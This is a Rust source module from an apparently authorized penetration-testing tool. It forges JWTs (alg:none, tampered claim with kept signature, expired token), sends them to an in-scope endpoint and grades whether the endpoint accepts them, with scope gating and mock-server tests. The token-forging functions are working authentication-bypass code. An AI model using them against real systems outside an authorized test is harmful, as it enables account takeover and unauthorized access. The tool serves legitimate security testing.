//! JWT validation executor (directive Ã‚Â§3, Ã‚Â§2 Phase 4).
//!
//! Executes three deterministic, non-destructive token tests against an endpoint
//! that accepts a JWT, and confirms only when the endpoint actually honours a
//! token it must reject:
//!
//! * **Algorithm confusion (`alg: none`)** Ã¢â‚¬â€ the signature is stripped and the
//!   header rewritten to `none`. Acceptance means the server trusts the header's
//!   algorithm instead of pinning one.
//! * **Tampered claim** Ã¢â‚¬â€ a claim is altered while the original signature is
//!   kept. Acceptance means the signature is not verified at all.
//! * **Expired token** Ã¢â‚¬â€ only run when a genuinely expired, validly-signed token
//!   is supplied by the operator, or when the supplied token's own `exp` is
//!   already in the past. We cannot forge a validly-signed expired token without
//!   the signing key, so without one this test is reported as needing manual
//!   verification rather than guessed at.
//!
//! Every positive is reproduced once before it can be called `Confirmed`.

use serde::{Deserialize, Serialize};

use crate::network::client::HttpClient;
use crate::network::models::HttpBody;
use crate::network::request_builder::RequestBuilder;
use crate::offensive::confidence::{EvidenceFacts, ExploitConfidence};
use crate::offensive::idor::Snapshot;
use crate::offensive::safety::SafetyPolicy;

const OPERATION: &str = "jwt_verify_nondestructive";
const CONTROL_TOKEN: &str = "sentinel.invalid.control";

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum JwtTest {
    AlgNone,
    TamperedClaim,
    Expired,
}

impl JwtTest {
    pub fn label(&self) -> &'static str {
        match self {
            Self::AlgNone => "alg:none algorithm confusion",
            Self::TamperedClaim => "tampered claim with original signature",
            Self::Expired => "expired token accepted",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct JwtPlan {
    pub hypothesis_id: String,
    pub url: String,
    pub method: String,
    /// Header carrying the token, e.g. `Authorization`.
    pub header_name: String,
    /// Template with `{token}`, e.g. `Bearer {token}`.
    pub header_template: String,
    /// The valid token observed for this endpoint.
    pub token: String,
    /// A genuinely expired but validly-signed token, when the operator has one.
    pub expired_token: Option<String>,
    /// Claim to alter for the tamper test, and its replacement value.
    pub tamper_claim: String,
    pub tamper_value: serde_json::Value,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct JwtTestResult {
    pub test: JwtTest,
    pub accepted: bool,
    pub status: u16,
    pub note: String,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct JwtOutcome {
    pub hypothesis_id: String,
    pub executed: bool,
    pub facts: EvidenceFacts,
    pub confidence: ExploitConfidence,
    pub baseline: Option<Snapshot>,
    pub results: Vec<JwtTestResult>,
    pub requests_sent: usize,
    pub notes: Vec<String>,
}

fn refused(hypothesis_id: &str, note: String) -> JwtOutcome {
    JwtOutcome {
        hypothesis_id: hypothesis_id.to_string(),
        executed: false,
        facts: EvidenceFacts::default(),
        confidence: ExploitConfidence::NeedsManualVerification,
        baseline: None,
        results: Vec::new(),
        requests_sent: 0,
        notes: vec![note],
    }
}

/// Pure decision core: any accepted forged token is a positive; it is only
/// `Confirmed` once reproduced.
pub fn assess(
    baseline_established: bool,
    results: &[JwtTestResult],
    reproduced: bool,
) -> (EvidenceFacts, ExploitConfidence) {
    let accepted = results.iter().any(|r| r.accepted);
    let facts = EvidenceFacts {
        baseline_established,
        positive_differential: baseline_established && accepted,
        reproduced: baseline_established && accepted && reproduced,
        safely_testable: true,
        informational_only: false,
    };
    let confidence = ExploitConfidence::from_evidence(facts);
    (facts, confidence)
}

/// Split a JWT into its three segments.
pub fn segments(token: &str) -> Option<(&str, &str, &str)> {
    let mut it = token.trim().split('.');
    let (h, p, s) = (it.next()?, it.next()?, it.next()?);
    if it.next().is_some() || h.is_empty() || p.is_empty() {
        return None;
    }
    Some((h, p, s))
}

/// Decode the payload segment as JSON.
pub fn claims(token: &str) -> Option<serde_json::Value> {
    let (_, payload, _) = segments(token)?;
    let bytes = b64url_decode(payload)?;
    serde_json::from_slice(&bytes).ok()
}

/// True when the token's own `exp` is in the past relative to `now_unix`.
pub fn is_expired(token: &str, now_unix: i64) -> bool {
    claims(token)
        .and_then(|c| c.get("exp").and_then(|e| e.as_i64()))
        .map(|exp| exp < now_unix)
        .unwrap_or(false)
}

/// Build the `alg:none` variant: header rewritten, signature removed.
pub fn alg_none_variant(token: &str) -> Option<String> {
    let (_, payload, _) = segments(token)?;
    let header = b64url_encode(br#"{"alg":"none","typ":"JWT"}"#);
    Some(format!("{header}.{payload}."))
}

/// Build the tampered-claim variant: payload altered, original signature kept.
pub fn tampered_variant(token: &str, claim: &str, value: &serde_json::Value) -> Option<String> {
    let (header, payload, signature) = segments(token)?;
    let mut claims = claims(token)?;
    let obj = claims.as_object_mut()?;
    obj.insert(claim.to_string(), value.clone());
    let encoded = b64url_encode(serde_json::to_string(&claims).ok()?.as_bytes());
    let _ = payload;
    Some(format!("{header}.{encoded}.{signature}"))
}

pub fn b64url_encode(input: &[u8]) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    let mut out = String::new();
    for chunk in input.chunks(3) {
        let b = [
            chunk[0],
            *chunk.get(1).unwrap_or(&0),
            *chunk.get(2).unwrap_or(&0),
        ];
        let n = ((b[0] as u32) << 16) | ((b[1] as u32) << 8) | b[2] as u32;
        out.push(TABLE[(n >> 18) as usize & 63] as char);
        out.push(TABLE[(n >> 12) as usize & 63] as char);
        if chunk.len() > 1 {
            out.push(TABLE[(n >> 6) as usize & 63] as char);
        }
        if chunk.len() > 2 {
            out.push(TABLE[n as usize & 63] as char);
        }
    }
    out
}

pub fn b64url_decode(input: &str) -> Option<Vec<u8>> {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    let mut out = Vec::new();
    let mut buf = 0u32;
    let mut bits = 0u32;
    for c in input.bytes() {
        if c == b'=' {
            break;
        }
        let v = TABLE.iter().position(|&t| t == c)? as u32;
        buf = (buf << 6) | v;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((buf >> bits) as u8);
        }
    }
    Some(out)
}

/// Execute the token tests. Scope is checked before anything is sent.
pub async fn run(
    client: &HttpClient,
    policy: &SafetyPolicy,
    in_scope: impl Fn(&str) -> bool,
    plan: &JwtPlan,
    now_unix: i64,
) -> JwtOutcome {
    let gate = policy.evaluate(OPERATION);
    if !gate.allowed {
        return refused(
            &plan.hypothesis_id,
            format!("operation not permitted autonomously: {}", gate.reason),
        );
    }
    if !in_scope(&plan.url) {
        return refused(
            &plan.hypothesis_id,
            "target is outside the authorized scope; nothing was sent".into(),
        );
    }
    if segments(&plan.token).is_none() {
        return refused(
            &plan.hypothesis_id,
            "supplied token is not a three-segment JWT".into(),
        );
    }

    let mut notes = Vec::new();
    let mut sent = 0usize;

    let baseline = match fetch(client, plan, &plan.token).await {
        Ok(s) => {
            sent += 1;
            Some(s)
        }
        Err(e) => {
            notes.push(format!("baseline request failed: {e}"));
            None
        }
    };
    let baseline_established = baseline
        .as_ref()
        .map(|b| b.status == 200 && b.body_len > 0)
        .unwrap_or(false);

    let control = match fetch(client, plan, CONTROL_TOKEN).await {
        Ok(s) => {
            sent += 1;
            Some(s)
        }
        Err(e) => {
            notes.push(format!("control request failed: {e}"));
            None
        }
    };
    let auth_enforced = control
        .as_ref()
        .map(|c| !(200..300).contains(&c.status))
        .unwrap_or(false);
    if !auth_enforced {
        notes.push(
            "a control request with an invalid token also received a success response, so this endpoint does not appear to enforce authentication; token acceptance cannot prove a signature bypass here".into(),
        );
        return JwtOutcome {
            hypothesis_id: plan.hypothesis_id.clone(),
            executed: true,
            facts: EvidenceFacts {
                baseline_established: true,
                safely_testable: false,
                ..Default::default()
            },
            confidence: ExploitConfidence::NeedsManualVerification,
            baseline,
            results: Vec::new(),
            requests_sent: sent,
            notes,
        };
    }
    if control.is_none() {
        notes.push(
            "the control request with an invalid token could not be sent, so token acceptance was not verified against it".into(),
        );
        return JwtOutcome {
            hypothesis_id: plan.hypothesis_id.clone(),
            executed: true,
            facts: EvidenceFacts {
                baseline_established: true,
                safely_testable: false,
                ..Default::default()
            },
            confidence: ExploitConfidence::NeedsManualVerification,
            baseline,
            results: Vec::new(),
            requests_sent: sent,
            notes,
        };
    }

    let mut results = Vec::new();

    if let Some(variant) = alg_none_variant(&plan.token) {
        match fetch(client, plan, &variant).await {
            Ok(s) => {
                sent += 1;
                let accepted = baseline_established && s.status == 200 && s.body_len > 0;
                results.push(JwtTestResult {
                    test: JwtTest::AlgNone,
                    accepted,
                    status: s.status,
                    note: if accepted {
                        "endpoint accepted a token with no signature".into()
                    } else {
                        format!("rejected with {}", s.status)
                    },
                });
            }
            Err(e) => notes.push(format!("alg:none request failed: {e}")),
        }
    }

    if let Some(variant) = tampered_variant(&plan.token, &plan.tamper_claim, &plan.tamper_value) {
        match fetch(client, plan, &variant).await {
            Ok(s) => {
                sent += 1;
                let accepted = baseline_established && s.status == 200 && s.body_len > 0;
                results.push(JwtTestResult {
                    test: JwtTest::TamperedClaim,
                    accepted,
                    status: s.status,
                    note: if accepted {
                        format!("endpoint accepted an altered '{}' claim", plan.tamper_claim)
                    } else {
                        format!("rejected with {}", s.status)
                    },
                });
            }
            Err(e) => notes.push(format!("tampered-claim request failed: {e}")),
        }
    }

    let expired_candidate = plan
        .expired_token
        .clone()
        .filter(|t| segments(t).is_some() && is_expired(t, now_unix))
        .or_else(|| {
            if is_expired(&plan.token, now_unix) {
                Some(plan.token.clone())
            } else {
                None
            }
        });

    match expired_candidate {
        Some(ref token) => match fetch(client, plan, token).await {
            Ok(s) => {
                sent += 1;
                let accepted = baseline_established && s.status == 200 && s.body_len > 0;
                results.push(JwtTestResult {
                    test: JwtTest::Expired,
                    accepted,
                    status: s.status,
                    note: if accepted {
                        "endpoint accepted a token whose exp is in the past".into()
                    } else {
                        format!("rejected with {}", s.status)
                    },
                });
            }
            Err(e) => notes.push(format!("expired-token request failed: {e}")),
        },
        None => notes.push(
            "no genuinely expired signed token was supplied, so expiry enforcement was not tested"
                .into(),
        ),
    }

    let (facts, _) = assess(baseline_established, &results, false);
    let mut reproduced = false;
    if facts.positive_differential {
        if let Some(first) = results.iter().find(|r| r.accepted) {
            let variant = match first.test {
                JwtTest::AlgNone => alg_none_variant(&plan.token),
                JwtTest::TamperedClaim => {
                    tampered_variant(&plan.token, &plan.tamper_claim, &plan.tamper_value)
                }
                JwtTest::Expired => expired_candidate.clone(),
            };
            if let Some(v) = variant {
                if let Ok(s) = fetch(client, plan, &v).await {
                    sent += 1;
                    reproduced = s.status == 200 && s.body_len > 0;
                }
            }
        }
    }

    let (facts, confidence) = assess(baseline_established, &results, reproduced);
    if confidence.is_confirmed() {
        notes.push("a forged token was accepted on two independent requests".into());
    }

    JwtOutcome {
        hypothesis_id: plan.hypothesis_id.clone(),
        executed: true,
        facts,
        confidence,
        baseline,
        results,
        requests_sent: sent,
        notes,
    }
}

async fn fetch(client: &HttpClient, plan: &JwtPlan, token: &str) -> Result<Snapshot, String> {
    let value = plan.header_template.replace("{token}", token);
    let request = RequestBuilder::new(&plan.method, &plan.url)
        .header(&plan.header_name, &value)
        .build();
    let response = client.execute(request).await.map_err(|e| e.to_string())?;
    let body = body_text(&response.body);
    let content_type = response
        .headers
        .iter()
        .find(|h| h.name.eq_ignore_ascii_case("content-type"))
        .map(|h| h.value.clone());
    Ok(Snapshot {
        status: response.status_code,
        body_len: body.len(),
        body_hash: hash(&body),
        content_type,
    })
}

fn body_text(body: &HttpBody) -> String {
    match body {
        HttpBody::Text(s) => s.clone(),
        HttpBody::Bytes(v) => String::from_utf8_lossy(v).to_string(),
        HttpBody::Json(v) => v.to_string(),
        HttpBody::Empty => String::new(),
    }
}

fn hash(body: &str) -> String {
    use sha2::{Digest, Sha256};
    let mut h = Sha256::new();
    h.update(body.as_bytes());
    format!("{:x}", h.finalize())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::network::config::HttpClientConfig;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::Arc;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    fn token_with(claims: serde_json::Value) -> String {
        let header = b64url_encode(br#"{"alg":"HS256","typ":"JWT"}"#);
        let payload = b64url_encode(serde_json::to_string(&claims).unwrap().as_bytes());
        format!("{header}.{payload}.c2lnbmF0dXJl")
    }

    fn plan(url: &str, token: &str) -> JwtPlan {
        JwtPlan {
            hypothesis_id: "jwt-test".into(),
            url: url.into(),
            method: "GET".into(),
            header_name: "Authorization".into(),
            header_template: "Bearer {token}".into(),
            token: token.into(),
            expired_token: None,
            tamper_claim: "sub".into(),
            tamper_value: serde_json::json!("attacker"),
        }
    }

    #[test]
    fn alg_none_variant_strips_the_signature() {
        let t = token_with(serde_json::json!({"sub":"alice"}));
        let v = alg_none_variant(&t).unwrap();
        let (h, _, s) = segments(&v).unwrap();
        assert!(s.is_empty(), "signature must be removed");
        let header: serde_json::Value = serde_json::from_slice(&b64url_decode(h).unwrap()).unwrap();
        assert_eq!(header["alg"], "none");
    }

    #[test]
    fn tampered_variant_changes_the_claim_and_keeps_the_signature() {
        let t = token_with(serde_json::json!({"sub":"alice","role":"user"}));
        let v = tampered_variant(&t, "sub", &serde_json::json!("attacker")).unwrap();
        let (_, _, orig_sig) = segments(&t).unwrap();
        let (_, _, new_sig) = segments(&v).unwrap();
        assert_eq!(orig_sig, new_sig, "signature must be preserved");
        assert_eq!(claims(&v).unwrap()["sub"], "attacker");
    }

    #[test]
    fn expiry_is_read_from_the_exp_claim() {
        let expired = token_with(serde_json::json!({"exp": 1000}));
        let valid = token_with(serde_json::json!({"exp": 9_999_999_999i64}));
        assert!(is_expired(&expired, 2_000));
        assert!(!is_expired(&valid, 2_000));
        assert!(!is_expired("not.a.jwt", 2_000));
    }

    #[test]
    fn base64url_round_trips() {
        for s in ["", "a", "ab", "abc", "hello world", "{\"alg\":\"none\"}"] {
            let enc = b64url_encode(s.as_bytes());
            assert_eq!(b64url_decode(&enc).unwrap(), s.as_bytes());
        }
    }

    #[test]
    fn accepted_and_reproduced_is_confirmed() {
        let r = vec![JwtTestResult {
            test: JwtTest::AlgNone,
            accepted: true,
            status: 200,
            note: String::new(),
        }];
        let (_, c) = assess(true, &r, true);
        assert!(c.is_confirmed());
    }

    #[test]
    fn accepted_without_reproduction_is_high_confidence() {
        let r = vec![JwtTestResult {
            test: JwtTest::TamperedClaim,
            accepted: true,
            status: 200,
            note: String::new(),
        }];
        let (_, c) = assess(true, &r, false);
        assert_eq!(c, ExploitConfidence::HighConfidence);
    }

    #[test]
    fn all_rejected_is_only_potential() {
        let r = vec![JwtTestResult {
            test: JwtTest::AlgNone,
            accepted: false,
            status: 401,
            note: String::new(),
        }];
        let (_, c) = assess(true, &r, true);
        assert_eq!(c, ExploitConfidence::Potential);
    }

    async fn spawn_server(accepts_forged: bool, hits: Arc<AtomicUsize>) -> String {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else {
                    break;
                };
                let hits = hits.clone();
                tokio::spawn(async move {
                    let mut buf = vec![0u8; 8192];
                    let n = sock.read(&mut buf).await.unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]).to_string();
                    hits.fetch_add(1, Ordering::SeqCst);
                    let (status, body) = if req.contains(CONTROL_TOKEN) {
                        ("401 Unauthorized", "{\"error\":\"invalid token\"}")
                    } else {
                        let forged = req.contains(".eyJ") && req.contains("Bearer ");
                        if accepts_forged || !forged {
                            ("200 OK", "{\"user\":\"alice\",\"secret\":\"alpha\"}")
                        } else {
                            ("401 Unauthorized", "{\"error\":\"invalid token\"}")
                        }
                    };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                    let _ = sock.shutdown().await;
                });
            }
        });
        format!("http://{}", addr)
    }

    #[tokio::test]
    async fn end_to_end_confirms_when_forged_tokens_are_accepted() {
        let hits = Arc::new(AtomicUsize::new(0));
        let base = spawn_server(true, hits.clone()).await;
        let client = HttpClient::new(HttpClientConfig::default()).unwrap();
        let t = token_with(serde_json::json!({"sub":"alice","exp": 9_999_999_999i64}));
        let out = run(
            &client,
            &SafetyPolicy::default(),
            |u| u.starts_with(&base),
            &plan(&format!("{base}/api/me"), &t),
            2_000,
        )
        .await;
        assert!(out.executed);
        assert!(out.confidence.is_confirmed(), "notes: {:?}", out.notes);
        assert!(out
            .results
            .iter()
            .any(|r| r.test == JwtTest::AlgNone && r.accepted));
    }

    #[tokio::test]
    async fn end_to_end_does_not_confirm_when_tokens_are_rejected() {
        let hits = Arc::new(AtomicUsize::new(0));
        let base = spawn_server(false, hits.clone()).await;
        let client = HttpClient::new(HttpClientConfig::default()).unwrap();
        let t = token_with(serde_json::json!({"sub":"alice","exp": 9_999_999_999i64}));
        let out = run(
            &client,
            &SafetyPolicy::default(),
            |u| u.starts_with(&base),
            &plan(&format!("{base}/api/me"), &t),
            2_000,
        )
        .await;
        assert!(out.executed);
        assert!(!out.confidence.is_confirmed());
    }

    #[tokio::test]
    async fn out_of_scope_sends_nothing() {
        let hits = Arc::new(AtomicUsize::new(0));
        let base = spawn_server(true, hits.clone()).await;
        let client = HttpClient::new(HttpClientConfig::default()).unwrap();
        let t = token_with(serde_json::json!({"sub":"alice"}));
        let out = run(
            &client,
            &SafetyPolicy::default(),
            |_| false,
            &plan(&format!("{base}/api/me"), &t),
            2_000,
        )
        .await;
        assert!(!out.executed);
        assert_eq!(out.requests_sent, 0);
        assert_eq!(hits.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn an_endpoint_without_authentication_cannot_prove_a_bypass() {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else {
                    break;
                };
                tokio::spawn(async move {
                    let mut buf = vec![0u8; 8192];
                    let n = sock.read(&mut buf).await.unwrap_or(0);
                    let _ = n;
                    let resp = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 26\r\nConnection: close\r\n\r\n{\"open\":\"no auth at all\"}";
                    let _ = sock.write_all(resp.as_bytes()).await;
                    let _ = sock.shutdown().await;
                });
            }
        });
        let base = format!("http://{}", addr);
        let client = HttpClient::new(HttpClientConfig::default()).unwrap();
        let t = token_with(serde_json::json!({"sub":"alice"}));
        let out = run(
            &client,
            &SafetyPolicy::default(),
            |u| u.starts_with(&base),
            &plan(&format!("{base}/api/me"), &t),
            2_000,
        )
        .await;
        assert!(out.executed);
        assert_eq!(out.confidence, ExploitConfidence::NeedsManualVerification);
        assert!(out
            .notes
            .iter()
            .any(|n| n.contains("does not appear to enforce authentication")));
    }
}
